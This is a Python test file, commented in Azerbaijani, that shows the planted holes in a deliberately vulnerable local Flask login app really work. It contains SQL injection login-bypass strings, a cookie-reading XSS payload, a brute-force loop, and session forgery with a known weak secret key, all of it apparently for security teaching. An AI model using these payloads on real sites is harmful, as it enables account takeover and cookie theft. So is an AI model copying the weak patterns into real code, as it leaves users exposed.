"""
Zəif versiyada hər hücumun İŞLƏDİYİNİ sübut edən testlər (proof of concept).
Bütün testlər Flask test klienti ilə lokal, yaddaşda işləyir — heç bir real serverə sorğu getmir.
"""
import sqlite3

from flask.sessions import SecureCookieSessionInterface


def login(client, username, password, **extra):
    return client.post("/login", data={"username": username, "password": password, **extra})


# [VULN-1] SQL Injection
def test_sqli_login_bypass(vuln):
    # Sorğu belə olur: ... WHERE username = 'admin' --' AND password = '...'
    # "--" SQL şərhidir, şifrə yoxlaması tamamilə ləğv olunur.
    resp = login(vuln, "admin' --", "istenilen-sey")
    assert resp.status_code == 302
    with vuln.session_transaction() as s:
        assert s["user"] == "admin"
        assert s["role"] == "admin"


def test_sqli_always_true(vuln):
    resp = login(vuln, "x", "' OR '1'='1")
    assert resp.status_code == 302  # ilk istifadəçi (admin) kimi daxil olur


def test_sqli_error_leaks_db_details(vuln):
    resp = login(vuln, "'", "x")
    assert resp.status_code == 500
    assert "DB xətası" in resp.get_data(as_text=True)


# [VULN-2] Açıq mətnli şifrələr
def test_passwords_stored_in_plaintext(vuln_app):
    db = sqlite3.connect(vuln_app.config["DATABASE"])
    row = db.execute("SELECT password FROM users WHERE username='admin'").fetchone()
    assert row[0] == "admin2024"


# [VULN-3] Brute-force qoruması yoxdur
def test_no_brute_force_protection(vuln):
    for i in range(200):
        assert login(vuln, "aysel", f"wrong{i}").status_code == 401
    # 200 uğursuz cəhddən sonra da doğru şifrə qəbul olunur — heç bir kilid yoxdur.
    assert login(vuln, "aysel", "sunshine").status_code == 302


# [VULN-4] Reflected XSS
def test_reflected_xss(vuln):
    payload = "<script>alert(document.cookie)</script>"
    body = login(vuln, payload, "x").get_data(as_text=True)
    assert payload in body  # escape olunmadan səhifəyə yazılıb


# [VULN-5] User enumeration
def test_user_enumeration(vuln):
    existing = login(vuln, "aysel", "wrong").get_data(as_text=True)
    missing = login(vuln, "yoxdur", "wrong").get_data(as_text=True)
    assert "Şifrə yanlışdır" in existing
    assert "tapılmadı" in missing


# [VULN-6] Zəif SECRET_KEY => session saxtalaşdırma
def test_session_forgery_with_known_secret(vuln_app):
    serializer = SecureCookieSessionInterface().get_signing_serializer(vuln_app)
    # Hücumçu kodda görünən "secret123" açarı ilə öz cookie-sini imzalayır:
    forged = serializer.dumps({"user": "hacker", "role": "admin"})
    client = vuln_app.test_client()
    client.set_cookie("session", forged)
    body = client.get("/").get_data(as_text=True)
    assert "Rol: admin" in body


def test_session_cookie_not_secure(vuln):
    resp = login(vuln, "aysel", "sunshine")
    cookie = resp.headers.get("Set-Cookie", "")
    assert "Secure" not in cookie
    assert "SameSite" not in cookie


# [VULN-7] CSRF qoruması yoxdur
def test_no_csrf_token_required(vuln):
    # Başqa saytdakı gizli forma eyni POST-u göndərə bilər.
    assert login(vuln, "aysel", "sunshine").status_code == 302


# [VULN-9] Təhlükəsizlik başlıqları yoxdur
def test_no_security_headers(vuln):
    resp = vuln.get("/")
    for h in ("Content-Security-Policy", "X-Frame-Options", "Strict-Transport-Security"):
        assert h not in resp.headers
